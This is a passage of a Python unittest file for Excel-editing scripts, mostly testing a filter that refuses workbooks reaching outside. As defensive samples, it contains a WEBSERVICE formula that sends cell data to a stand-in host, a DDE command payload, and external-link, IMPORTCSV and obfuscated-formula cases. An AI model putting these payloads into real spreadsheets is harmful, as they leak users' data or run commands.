            self.assertLess(xml.index(b"legacyDrawing "), xml.index(b"legacyDrawingHF"))

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_reads_the_comment_and_keeps_manual_values(self):
        _, path = self.presentation()
        noted, out = self.tmp / "n1.xlsx", self.tmp / "n2.xlsx"
        self.assertEqual(run("comment.py", path, "--sheet", "Riepilogo", "--cell", "B2", "--text", "uno",
                             "--out", noted).returncode, 0)
        r = run("comment.py", noted, "--sheet", "Riepilogo", "--cell", "B3", "--text", "due", "--out", out)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        r = run("excel.py", "check", out)
        self.assertIn("errors: 0", r.stdout, r.stdout + r.stderr)

    def test_tools_are_reported_by_a_script_and_not_by_an_inline_command(self):
        r = run("describe.py", "--tools")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("openpyxl:", r.stdout)
        for name in ("SKILL.md", "references/editing.md"):
            self.assertNotIn("python -c", (SCRIPTS.parent / name).read_text(encoding="utf-8"))

    # ---- safety, previous rounds ----
    def rewrite(self, source, name, changes):
        """A copy of a package with parts added or replaced."""
        target = self.tmp / name
        with zipfile.ZipFile(source) as z, zipfile.ZipFile(target, "w") as out:
            for item in z.namelist():
                if item not in changes:
                    out.writestr(item, z.read(item))
            for item, data in changes.items():
                out.writestr(item, data)
        return target

    def test_formulas_that_reach_outside_are_refused_before_excel_opens_them(self):
        wb = openpyxl.Workbook()
        wb.active["A1"] = '=WEBSERVICE("http://127.0.0.1:9/?d="&B1)'
        wb.active["A2"] = '="WEBSERVICE("'  # only text
        path = self.tmp / "w.xlsx"
        wb.save(path)
        for command in (("excel.py", "check", path), ("render.py", path), ("recalc.py", path)):
            r = run(*command)
            self.assertNotEqual(r.returncode, 0, command)
            if "LibreOffice" not in r.stdout + r.stderr:  # neither program here: said, and nothing opened
                self.assertIn("Sheet!A1 (WEBSERVICE)", r.stdout + r.stderr, command)
        self.assertEqual(excel.outside_call("cmd|'/c calc'!A0"), "DDE")
        self.assertIsNone(excel.outside_call("'A|B'!A1+SUM(1,2)"))

    def test_outside_links_are_cut_in_the_copy_and_block_saving(self):
        wb = openpyxl.Workbook()
        wb.active["A1"] = "x"
        wb.active["A1"].hyperlink = "https://example.com/"
        first = self.tmp / "h.xlsx"
        wb.save(first)
        with zipfile.ZipFile(first) as z:
            rels = z.read("xl/worksheets/_rels/sheet1.xml.rels").replace(
                b"</Relationships>", b'<Relationship Id="r9" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
                b'relationships/image" Target="http://127.0.0.1:9/p.png" TargetMode="External"/></Relationships>')
        path = self.rewrite(first, "l.xlsx", {"xl/worksheets/_rels/sheet1.xml.rels": rels})
        folder = self.tmp / "copy"
        folder.mkdir()
        with zipfile.ZipFile(excel.safe_copy(path, folder)) as z:
            text = b"".join(z.read(n) for n in z.namelist() if n.endswith(".rels"))
        self.assertNotIn(b"127.0.0.1", text)
        self.assertIn(b"https://example.com/", text)  # hyperlinks stay
        with self.assertRaises(excel.Refused):
            excel.safe_copy(path, folder, editing=True)

    def test_password_protected_files_are_refused_at_once(self):
        path = self.tmp / "p.xlsx"
        path.write_bytes(b"\xd0\xcf\x11\xe0" + b"0" * 64)
        r = run("excel.py", "check", path)
        self.assertEqual(r.returncode, 2)
        self.assertIn("password" if excel.available() else "Excel is not available", r.stdout + r.stderr)

    def test_sandbox_does_not_start_excel(self):
        real = excel.low_integrity
        excel.low_integrity = lambda: True
        try:
            code, output = excel.run("check", self.tmp / "none.xlsx")
        finally:
            excel.low_integrity = real
        self.assertEqual(code, 2)
        self.assertIn("sandbox", output)

    def test_nothing_is_overwritten_and_long_montages_are_split(self):
        path = self.tmp / "a.xlsx"
        h.save(openpyxl.Workbook(), path)
        h.save(openpyxl.Workbook(), path)  # ours: a second save is fine
        other = self.tmp / "b.xlsx"
        other.write_bytes(b"the user's")
        with self.assertRaises(FileExistsError):
            h.save(openpyxl.Workbook(), other)
        r = run("recalc.py", path, "--inplace")
        self.assertIn("never overwritten", r.stderr)
        sys.path.insert(0, str(SCRIPTS))
        import render
        out = self.tmp / "a-render"
        out.mkdir()
        (out / "mine.png").write_bytes(b"x")
        self.assertEqual(render.output_folder(path).name, "a-render-2")
        with self.assertRaises(SystemExit):
            render.output_folder(path, out)
        self.assertTrue((out / "mine.png").exists())

    def test_describe_reports_what_openpyxl_would_drop_and_signatures(self):
        wb = openpyxl.Workbook()
        first = self.tmp / "d.xlsx"
        wb.save(first)
        with zipfile.ZipFile(first) as z:
            sheet = z.read("xl/worksheets/sheet1.xml")
        sheet = sheet.replace(b"</worksheet>", b'<extLst><ext><x14:sparklineGroup xmlns:x14="u"/>'
                                               b'<x14:dataValidation xmlns:x14="u"/></ext></extLst></worksheet>')
        path = self.rewrite(first, "e.xlsx", {"xl/worksheets/sheet1.xml": sheet, "_xmlsignatures/sig1.xml": b"<s/>",
                                              "xl/threadedComments/threadedComment1.xml": b"<t/>",
                                              "xl/drawings/drawing1.xml": b"<xdr:wsDr><xdr:sp></xdr:sp></xdr:wsDr>"})
        parts = describe_module.risky_parts(path)
        for label in ("sparklines", "extended data validations", "threaded comments", "text boxes or shapes"):
            self.assertIn(label, parts)
        self.assertTrue(describe_module.signed(path))
        r = run("comment.py", path, "--sheet", "Sheet", "--cell", "A1", "--text", "x", "--out", self.tmp / "o.xlsx")
        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)

    def test_comments_are_added_and_changed_keeping_the_others(self):
        wb = openpyxl.Workbook()
        wb.active["A1"] = 1
        wb.active["A1"].comment = openpyxl.comments.Comment("vecchio", "Anna")
        path = self.tmp / "c.xlsx"
        wb.save(path)
        a, b = self.tmp / "c1.xlsx", self.tmp / "c2.xlsx"
        self.assertEqual(run("comment.py", path, "--sheet", "Sheet", "--cell", "B2", "--text", "nuovo",
                             "--out", a).returncode, 0)
        self.assertEqual(run("comment.py", a, "--sheet", "Sheet", "--cell", "A1", "--text", "x", "--out", b).returncode, 2)
        self.assertEqual(run("comment.py", a, "--sheet", "Sheet", "--cell", "A1", "--text", "più", "--append",
                             "--out", b).returncode, 0)
        ws = openpyxl.load_workbook(b).active
        self.assertEqual((ws["A1"].comment.text, ws["B2"].comment.text), ("vecchio\npiù", "nuovo"))

    def test_every_cell_font_is_named(self):
        ws, _ = self.presentation()
        self.assertEqual({c.font.name for row in ws.iter_rows() for c in row if c.has_style}, {"Calibri"})

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_keeps_notes_on_the_old_line_and_saves_computed_values(self):
        _, path = self.presentation()
        wb = openpyxl.load_workbook(path)
        ws = wb["Riepilogo"]
        ws["B10"].comment = openpyxl.comments.Comment("nota di marzo", "Anna")
        ws["A10"].hyperlink = "https://example.com/marzo"
        ws["C10"].fill = PatternFill("solid", fgColor="FFFF00")
        dv = DataValidation(type="whole", operator="greaterThan", formula1="0")
        ws.add_data_validation(dv)
        dv.add("B10")
        marked = self.tmp / "marked.xlsx"
        wb.save(marked)
        out = self.tmp / "q.xlsx"
        r = run("excel.py", "append-row", marked, "--sheet", "Riepilogo", "--row", "10", "--kind", "continue",
                "--values", '{"A": "Apr", "B": 1000, "C": -1}', "--out", out)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        ws = openpyxl.load_workbook(out)["Riepilogo"]
        self.assertEqual((ws["B10"].comment.text.strip()[-13:], ws["B11"].comment), ("nota di marzo", None))
        self.assertEqual((ws["A10"].hyperlink is not None, ws["A11"].hyperlink), (True, None))
        # the last line is copied natively: its look and validation go on to the new one, notes and links do not
        self.assertEqual((ws["C10"].fill.fgColor.rgb[-6:], ws["C11"].fill.fgColor.rgb[-6:]), ("FFFF00", "FFFF00"))
        cells = " ".join(str(v.sqref) for v in ws.data_validations.dataValidation)
        self.assertEqual(cells, "B10:B11")
        values = self.tmp / "values.xlsx"
        r = run("excel.py", "recalc", out, "--out", values)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(openpyxl.load_workbook(values, data_only=True)["Riepilogo"]["B12"].value, 4450)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_adds_a_calculated_column_without_touching_the_chart(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        h.write_rows(ws, [["Mese", "Ricavi", "Costi"], ["Gen", 10, 6], ["Feb", 12, 7]])
        h.add_chart(ws, "column", "B1:C3", "A2:A3", "Ricavi e costi", anchor="F2")
        path = self.tmp / "v.xlsx"
        h.save(wb, path)
        values = '{"1": "Margine %", "2": "=(B2-C2)/B2", "3": "=(B3-C3)/B3"}'
        base = ("excel.py", "append-column", path, "--sheet", "Sheet", "--column", "C", "--values", values)
        # the chart draws the old last column: kept, on purpose
        r = run(*base, "--kind", "continue", "--keep", "grafico:1/serie:2", "--out", self.tmp / "c.xlsx")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        chart = openpyxl.load_workbook(self.tmp / "c.xlsx").active._charts[0]
        self.assertEqual([x.val.numRef.f.split("!")[1] for x in chart.series], ["$B$2:$B$3", "$C$2:$C$3"])
        out = self.tmp / "ok.xlsx"
        r = run(*base, "--kind", "separate", "--format", "0.0%", "--out", out)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        ws = openpyxl.load_workbook(out).active
        self.assertEqual(ws["D2"].number_format, "0.0%")
        self.assertEqual([x.val.numRef.f.split("!")[1] for x in ws._charts[0].series], ["$B$2:$B$3", "$C$2:$C$3"])

    # ---- defects found by the independent review ----
    def price_list(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "Listino"
        h.write_rows(ws, [["Articolo", "Prezzo", "Incidenza", "Ivato"]]
                     + [[n, p, f"=B{r}/$B$5", f"=B{r}*(1+$B$7)"] for r, n, p in
                        ((2, "Penna", 10), (3, "Quaderno", 20), (4, "Gomma", 30))]
                     + [["Totale", "=SUM(B2:B4)", "=SUM(C2:C4)", "=SUM(D2:D4)"]])
        ws["A7"], ws["B7"] = "IVA", 0.22
        other = wb.create_sheet("Preventivo")
        other["B1"], other["B2"] = "=Listino!B4", "=PrezzoGomma*2"
        wb.defined_names["PrezzoGomma"] = openpyxl.workbook.defined_name.DefinedName(
            "PrezzoGomma", attr_text="Listino!$B$4")
        path = self.tmp / "listino.xlsx"
        wb.save(path)
        return path

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_append_keeps_absolute_single_and_named_references(self):
        out = self.tmp / "l.xlsx"
        r = run("excel.py", "append-row", self.price_list(), "--sheet", "listino", "--row", "4", "--kind", "continue",
                "--values", '{"A": "01/02/2027", "B": 40}', "--out", out,
                "--keep", "Preventivo!B1,nome:PrezzoGomma")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        wb = openpyxl.load_workbook(out)
        ws = wb["Listino"]
        self.assertEqual(ws["A5"].value, "01/02/2027")  # a string stays text
        self.assertEqual([ws[c].value for c in ("C5", "D5", "B6", "C4")],
                         ["=B5/$B$6", "=B5*(1+$B$8)", "=SUM(B2:B5)", "=B4/$B$6"])
        self.assertEqual([wb["Preventivo"]["B1"].value, wb.defined_names["PrezzoGomma"].attr_text],
                         ["=Listino!B4", "Listino!$B$4"])

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_append_keeps_the_label_in_merged_cells(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        h.write_rows(ws, [["Mese", None, "Importo"], ["Gen", None, 100], ["Feb", None, 200],
                          ["Totale", None, "=SUM(C2:C3)"]])
        for r in range(1, 5):
            ws.merge_cells(f"A{r}:B{r}")
        path, out = self.tmp / "u.xlsx", self.tmp / "u2.xlsx"
        wb.save(path)
        r = run("excel.py", "append-row", path, "--sheet", "Sheet", "--row", "3", "--kind", "continue",
                "--values", '{"A": "Mar", "C": 300}', "--out", out)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        ws = openpyxl.load_workbook(out).active
        self.assertEqual([ws["A4"].value, ws["C4"].value, ws["C5"].value], ["Mar", 300, "=SUM(C2:C4)"])

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_check_finds_errors_whatever_the_language(self):
        wb = openpyxl.Workbook()
        for formula in ("=nomeinesistente+1", "=VLOOKUP(9,C1:D2,2,FALSE)", '="a"*1', "=1/0"):
            wb.active.append([formula])
        path = self.tmp / "e.xlsx"
        wb.save(path)
        r = run("excel.py", "check", path)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("errors: 4", r.stdout)

    def linked(self, source, name, part, data, link, kind):
        """A copy of a package with one more part, linked and declared as Office does."""
        with zipfile.ZipFile(source) as z:
            kinds, rels = z.read("[Content_Types].xml"), z.read("xl/_rels/workbook.xml.rels")
        kinds = kinds.replace(b"</Types>", f'<Override PartName="/{part}" ContentType="{kind}"/></Types>'.encode())
        rels = rels.replace(b"</Relationships>", f'<Relationship Id="x9" Type="http://schemas.openxmlformats.org/'
                            f'officeDocument/2006/relationships/{link}" Target="/{part}"/></Relationships>'.encode())
        return self.rewrite(source, name, {part: data, "[Content_Types].xml": kinds,
                                           "xl/_rels/workbook.xml.rels": rels})

    def test_outside_references_are_refused_in_any_part_name_or_folder(self):
        wb = openpyxl.Workbook()
        wb.active["A1"] = 1
        path = self.tmp / "p.xlsx"
        wb.save(path)
        sheet = ('<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1">'
                 '<c r="A1"><f>%s</f></c></row></sheetData></worksheet>')
        call = 'WEBSERVICE("http://127.0.0.1:9/")'
        link = "http://127.0.0.1:9/"
        for part, formula in (("xl/worksheets/s.xml", "SUM(T[a'#b])&amp;" + call), ("xl/worksheets/s.XML", call),
                              ("libro/s.xml", call), ("xl/worksheets/s.xml", f"'{link}[a.xlsx]S'!A1"),
                              ("xl/worksheets/s.xml", '_xlfn._xlws.IMPORTCSV("x")')):
            bad = self.linked(path, "bad.xlsx", part, (sheet % formula).encode(), "worksheet",
                              "application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml")
            with self.assertRaises(excel.Refused, msg=(part, formula)), tempfile.TemporaryDirectory() as folder:
                excel.safe_copy(bad, folder)
        renamed = self.linked(path, "c.xlsx", "xl/conn2.xml", b'<connections><connection id="1"/></connections>',
                              "connections", "application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml")
        with self.assertRaises(excel.Refused), tempfile.TemporaryDirectory() as folder:
            excel.safe_copy(renamed, folder)

    def test_save_with_a_chart_sheet_never_destroys_the_file(self):
        wb = openpyxl.Workbook()
        h.write_rows(wb.active, [["Mese", "Ricavi"], ["Gen", 10]])
        h.add_chart(wb.active, "column", "B1:B2", "A2:A2", "Ricavi")
        chart = BarChart()
        chart.add_data(Reference(wb.active, min_col=2, min_row=1, max_row=2), titles_from_data=True)
        wb.create_chartsheet("Grafico").add_chart(chart)
        path = self.tmp / "cs.xlsx"
        h.save(wb, path)
        self.assertEqual(openpyxl.load_workbook(path).sheetnames, ["Sheet", "Grafico"])

    def test_describe_accepts_normal_sheet_names_formats_and_codes(self):
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "Dell'anno, 1"
        h.write_rows(ws, [["P.IVA", "2027", "Importo"], ["12345678901", "2026", 5]])
        ws["C2"].number_format = '#,##0 "euro, IVA esclusa"'
        h.autofit_columns(ws)
        ws.column_dimensions["C"].width = 30
        ws.print_area = "A1:C2"
        for name in ("Gen 27", "Feb 27"):
            wb.create_sheet(name)["A1"] = 1
        other = wb.create_sheet("Uso")
        other["A1"], other["A2"] = "='Dell''anno, 1'!C2", "=SUM('Gen 27:Feb 27'!A1)"
        h.add_chart(ws, "column", "C1:C2", "A2:A2", "Importi")
        path = self.tmp / "n.xlsx"
        h.save(wb, path)
        self.assertEqual(describe_module.check(path), [])
        with self.assertRaises(ValueError):
            h.data_table(openpyxl.Workbook().active, [])

    def test_comment_keeps_note_sizes_bold_words_and_templates(self):
        from openpyxl.cell.rich_text import CellRichText, TextBlock
        from openpyxl.cell.text import InlineFont
        wb = openpyxl.Workbook()
        wb.active["A1"] = CellRichText(["Nota ", TextBlock(InlineFont(b=True), "forte")])
        wb.active["B1"].comment = openpyxl.comments.Comment("lunga", "A", width=400, height=267)
        wb.template = True
        path, out = self.tmp / "m.xltx", self.tmp / "m.xlsx"
        wb.save(path)
        r = run("comment.py", path, "--sheet", "Sheet", "--cell", "C1", "--text", "nuova", "--out", out)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        with zipfile.ZipFile(out) as z:
            self.assertNotIn(b"template.main", z.read("[Content_Types].xml"))
            self.assertIn(b"width:400px", b"".join(z.read(n) for n in z.namelist() if n.endswith(".vml")))
        self.assertIsInstance(openpyxl.load_workbook(out, rich_text=True).active["A1"].value, CellRichText)

    def test_programs_are_never_taken_from_the_working_or_document_folder(self):
        planted = self.tmp / ("soffice.exe" if os.name == "nt" else "soffice")
        planted.write_bytes(b"")
        planted.chmod(0o755)
        saved, where, paths = os.environ.get("PATH", ""), os.getcwd(), render.SOFFICE_PATHS
        removed = os.environ.pop("NoDefaultCurrentDirectoryInExePath", None)
        try:
            os.chdir(self.tmp)
            os.environ["PATH"], render.SOFFICE_PATHS = os.pathsep.join([".", "", str(self.tmp)]), []
            self.assertIsNone(render.find_soffice(self.tmp / "a.docx"))
            if os.name == "nt":
                self.assertTrue(excel.powershell().lower().endswith(
                    "system32\\windowspowershell\\v1.0\\powershell.exe"))
        finally:
            os.chdir(where)
            os.environ["PATH"], render.SOFFICE_PATHS = saved, paths
            if removed is not None:
                os.environ["NoDefaultCurrentDirectoryInExePath"] = removed


    # ---- round 4: the filter reads what Office reads ----
    def package(self, changes, types=()):
        """A small workbook with parts replaced or added; `types` = (part, content type, link) of the added ones."""
        first = self.tmp / "base.xlsx"
        wb = openpyxl.Workbook()
        wb.active["A1"] = 1
        wb.active["B1"] = "=A1"
        wb.save(first)
        with zipfile.ZipFile(first) as z:
            kinds, sheet = z.read("[Content_Types].xml"), z.read("xl/worksheets/sheet1.xml")
            rels = z.read("xl/_rels/workbook.xml.rels")
        base = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"
        for n, (part, kind, link) in enumerate(types):
            kinds = kinds.replace(b"</Types>", f'<Override PartName="/{part}" ContentType="{kind}"/></Types>'.encode())
            rels = rels.replace(b"</Relationships>",
                                f'<Relationship Id="x{n}" Type="{base}{link}" Target="/{part}"/></Relationships>'.encode())
        changes = {name: data(sheet) if callable(data) else data for name, data in changes.items()}
        changes.setdefault("xl/_rels/workbook.xml.rels", rels)
        return self.rewrite(first, "w.xlsx", dict(changes, **{"[Content_Types].xml": kinds}))

    def refused(self, path):
        folder = self.tmp / "copy"
        folder.mkdir(exist_ok=True)
        try:
            excel.safe_copy(path, folder)
        except excel.Refused as reason:
            return str(reason)
        return ""

    def test_filter_reads_formulas_attributes_and_encodings_as_office_does(self):
        url = "http://127.0.0.1:9/x"
        drawing = "application/vnd.openxmlformats-officedocument.drawing+xml"
        controls = "application/vnd.ms-excel.controlproperties+xml"
        vml = "application/vnd.openxmlformats-officedocument.vmlDrawing"
        web = f'_xlfn.WEBSERVICE("{url}")'
        bad_formula = lambda inner: {"xl/worksheets/sheet1.xml": lambda s: s.replace(b"<f>A1</f>", inner)}
        cases = {
            "textlink": ({"xl/drawings/d9.xml": f"<d><sp textlink='{web}'/></d>".encode()}, drawing, "drawing"),
            "cellRange": ({"xl/drawings/d9.xml": f"<d><cameraTool cellRange='{web}'/></d>".encode()}, drawing, "drawing"),
            "fmlaRange": ({"xl/ctrlProps/d9.xml": f"<formControlPr fmlaRange='{web}'/>".encode()}, controls, "ctrlProp"),
            "althref": ({"xl/drawings/d9.vml": f'<xml xmlns:o="o"><fill src="x.png" o:althref="{url}"/></xml>'.encode()}, vml, "vmlDrawing"),
            "mixed slashes": ({"xl/drawings/d9.vml": rb'<xml><fill src="\/127.0.0.1@9\x.png"/></xml>'}, vml, "vmlDrawing"),
            "unknown kind": ({"xl/d9.xml": b"<a/>"}, "application/vnd.example+xml", "nothing"),
            "linked OLE": ({"xl/drawings/d9.xml": b"<d><oleObject link='[1]!x'/></d>"}, drawing, "drawing"),
        }
        for label, (parts, kind, link) in cases.items():
            self.assertTrue(self.refused(self.package(parts, [(n, kind, link) for n in parts])), label)
        sheets = {
            "foreign child": bad_formula(b'<f>_xlfn.WEB<q xmlns="u"/>SERVICE("' + url.encode() + b'")</f>'),
            "utf-16 without BOM": {"xl/worksheets/sheet1.xml": lambda s: s.decode().encode("utf-16-be")},
            "ebcdic": {"xl/worksheets/sheet1.xml": lambda s: s.decode().encode("cp037")},
            "name hiding a function": {"xl/workbook.xml": None},
        }
        for label, parts in sheets.items():
            if label == "name hiding a function":
                with zipfile.ZipFile(self.tmp / "base.xlsx") as z:
                    book = z.read("xl/workbook.xml").replace(
                        b"<definedNames/>", b"").replace(b"</sheets>", b'</sheets><definedNames><definedName name="FILES">1'
                                                         b'</definedName><definedName name="l">FILES("*")</definedName>'
                                                         b'</definedNames>')
                parts = {"xl/workbook.xml": book}
            self.assertTrue(self.refused(self.package(parts)), label)

    def test_filter_accepts_common_files_and_leaves_web_panes_out(self):
        pane = "application/vnd.ms-office.webextension+xml"
        path = self.package({"xl/webextensions/w.xml": b'<we id="http://x"/>'}, [("xl/webextensions/w.xml", pane, "webextension")])
        self.assertEqual(self.refused(path), "")
        with zipfile.ZipFile(self.tmp / "copy" / "w.xlsx") as z:
            self.assertNotIn("xl/webextensions/w.xml", z.namelist())
            self.assertNotIn(b"webextension", z.read("[Content_Types].xml"))
        with self.assertRaises(excel.Refused):  # a saved copy would lose the pane
            excel.safe_copy(path, self.tmp / "copy", editing=True)
        self.assertEqual(excel.outside_call("=SUM(_xlfn._TRO_ALL(A1:B9))"), None)

    # ---- round 5: the relationship says what a part is ----
    def test_filter_refuses_a_sheet_that_declares_another_kind(self):
        sheet = "xl/worksheets/sheet1.xml"
        for kind in ("application/vnd.openxmlformats-package.core-properties+xml", "application/octet-stream",
                     "image/png"):
            path = self.package({sheet: lambda s: s.replace(b"<f>A1</f>", b'<f>_xlfn.WEBSERVICE("x")</f>')})
            with zipfile.ZipFile(path) as z:
                kinds = z.read("[Content_Types].xml").replace(
                    b"application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml", kind.encode())
            self.assertIn("does not match", self.refused(self.rewrite(path, "k.xlsx", {"[Content_Types].xml": kinds})))

    def test_filter_drops_unlinked_parts_and_the_folder_excel_notes_down(self):
        path = self.package({"xl/loose.xml": b"<f>WEBSERVICE()</f>"})
        with zipfile.ZipFile(path) as z:
            book = z.read("xl/workbook.xml").replace(b"<workbookPr", b'<absPath url="\\\\server\\share\\"/><workbookPr')
        self.assertEqual(self.refused(self.rewrite(path, "p.xlsx", {"xl/workbook.xml": book})), "")
        with zipfile.ZipFile(self.tmp / "copy" / "p.xlsx") as z:
            self.assertNotIn("xl/loose.xml", z.namelist())
            self.assertNotIn(b"absPath", z.read("xl/workbook.xml"))

    def test_an_empty_column_under_a_header_does_not_end_the_block(self):
        cells = {(1, c): (None, "h") for c in (1, 2, 3, 4)}
        cells.update({(r, c): (None, 1.0) for r in (2, 3) for c in (1, 2, 4)})
        self.assertEqual(excel.refs.block_of(cells, True, 3, set()), (1, 4))
        gap = {(r, c): (None, 1.0) for r in (1, 2) for c in (1, 3)}
        self.assertEqual(excel.refs.block_of(gap, True, 2, set()), (1, 1))
        gap[2, 3] = ("=A2*2", 2.0)  # reads the same line: it belongs to the block
        self.assertEqual(excel.refs.block_of(gap, True, 2, set()), (1, 3))
        self.assertEqual(excel.refs.block_of(gap, True, 2, set(), "S", {"S|T": "A1:D2"}), (1, 4))

    def test_charts_from_one_row_are_refused(self):
        ws = openpyxl.Workbook().active
        ws.append(["a", 1, 2])
        with self.assertRaises(ValueError):
            h.add_chart(ws, "column", "B1:C1", "A1:A1", "x")

    # ---- round 4: continue never changes what was there ----
    def append(self, rows, values, kind="continue", row=None, names=(), sheets=(), column=None, prepare=None,
               extra=()):
        wb = openpyxl.Workbook()
        wb.active.title = "Dati"
        h.write_rows(wb.active, rows)
        for title, other in sheets:
            h.write_rows(wb.create_sheet(title), other)
        for name, value in names:
            wb.defined_names[name] = openpyxl.workbook.defined_name.DefinedName(name, attr_text=value)
        if prepare:
            prepare(wb)
        path, out, data = self.tmp / "in.xlsx", self.tmp / "out.xlsx", self.tmp / "v.json"
        out.unlink(missing_ok=True)
        wb.save(path)
        data.write_text(json.dumps(values), encoding="utf-8")
        where = ("append-column", "--column", column) if column else ("append-row", "--row", row or len(rows))
        extra = (("--format", "0") if kind == "separate" else ()) + tuple(extra)
        r = run("excel.py", where[0], path, "--sheet", "Dati", where[1], where[2], "--values-file", data, "--kind", kind,
                *extra, "--out", out)
        return r, out

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_saves_nothing_when_an_old_result_would_change(self):
        months = [["Voce", "Gen", "Feb", "Totale"], ["Ricavi", 100, 200, "=SUM(B2:C2)"], ["Costi", 60, 80, "=SUM(B3:C3)"]]
        for formula in ('=VLOOKUP("Ricavi",Dati!$A$2:$H$9,4,FALSE)', "=INDEX(Dati!A1:H9,2,4)"):
            r, out = self.append(months, {"1": "Mar", "2": 300, "3": 90}, column="C",
                                 sheets=[("Sintesi", [["x", formula]])])
            self.assertFalse(out.exists(), formula + r.stdout + r.stderr)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_copies_only_the_block_and_respects_the_1904_calendar(self):
        rows = [["Data", "Costo", None, "Altro", "Fisso"], [1, 10, None, None, 1], [2, 20, None, "k", "=$E$2*12"]]
        r, out = self.append(rows, {"A": "2027-01-01", "B": 30}, prepare=lambda wb: setattr(
            wb, "epoch", openpyxl.utils.datetime.CALENDAR_MAC_1904))
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        ws = openpyxl.load_workbook(out)["Dati"]
        self.assertEqual((str(ws["A4"].value)[:10], ws["D4"].value, ws["E4"].value), ("2027-01-01", None, None))

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_accepts_common_sheets(self):
        budget = [["Voce", 2025], ["RICAVI", None], ["Vendite", 100], ["Totale ricavi", "=SUM(B3:B3)"], ["COSTI", None],
                  ["Affitto", 30], ["Utenze", 20], ["Totale costi", "=SUM(B6:B7)"], ["Margine", "=B4-B8"]]
        # a year as heading and sections: where the block begins is not certain
        r, out = self.append(budget, {"A": "Pulizie", "B": 10}, row=7, extra=("--extend", "Dati!B8"))
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(openpyxl.load_workbook(out)["Dati"]["B9"].value, "=SUM(B6:B8)")
        rows = [["Voce", "Q", "IVA", "Quota"], ["a", 1, "=B2*Aliquota", "=B2/SUM($B$2:$B$3)"],
                ["b", 2, "=B3*Aliquota", "=B3/SUM($B$2:$B$3)"]]
        r, out = self.append(rows, {"A": "c", "B": 7}, names=[("Aliquota", "0.22")])
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        ws = openpyxl.load_workbook(out)["Dati"]
        self.assertEqual([ws[c].value for c in ("D2", "D4")], ["=B2/SUM($B$2:$B$4)", "=B4/SUM($B$2:$B$4)"])
        r, out = self.append([["a", "b"], [1, "=NOW()"], [2, "=RAND()"]], {"A": 3}, kind="separate")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("change by themselves", r.stdout)
        r, out = self.append([["Voce", "Q", "Importo"], ["a", 1, "=B2*2"]], {"A": "b"})
        self.assertIn("no value given", r.stdout, r.stderr)

    def test_a_table_beside_the_block_is_not_split_and_merged_cells_get_no_hidden_note(self):
        before = self.state()
        before["cells"]["S"][5, 10] = (None, "other")
        self.assertFalse(excel.plan(before, True, 4, "continue", set())["insert"])
        wb = openpyxl.Workbook()
        wb.active.merge_cells("B2:C3")
        path = self.tmp / "m.xlsx"
        wb.save(path)
        r = run("comment.py", path, "--sheet", "Sheet", "--cell", "C3", "--text", "x", "--out", self.tmp / "o.xlsx")
        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)

    @unittest.skipUnless(excel.available(), "Microsoft Excel not available")
    def test_excel_appends_to_3000_rows_within_the_default_time(self):
        rows = [["n", "q", "p", "tot", "a", "b", "c", "d"]] + [
            [i, 2, 3.5, f"=B{i + 2}*C{i + 2}", "x", i, f"=F{i + 2}+1", "y"] for i in range(3000)]
        r, out = self.append(rows, {"A": 3000, "B": 1, "C": 2, "E": "x", "F": 1, "H": "y"})
        self.assertEqual(r.returncode, 0, r.stdout[-500:] + r.stderr)


if __name__ == "__main__":
    unittest.main()
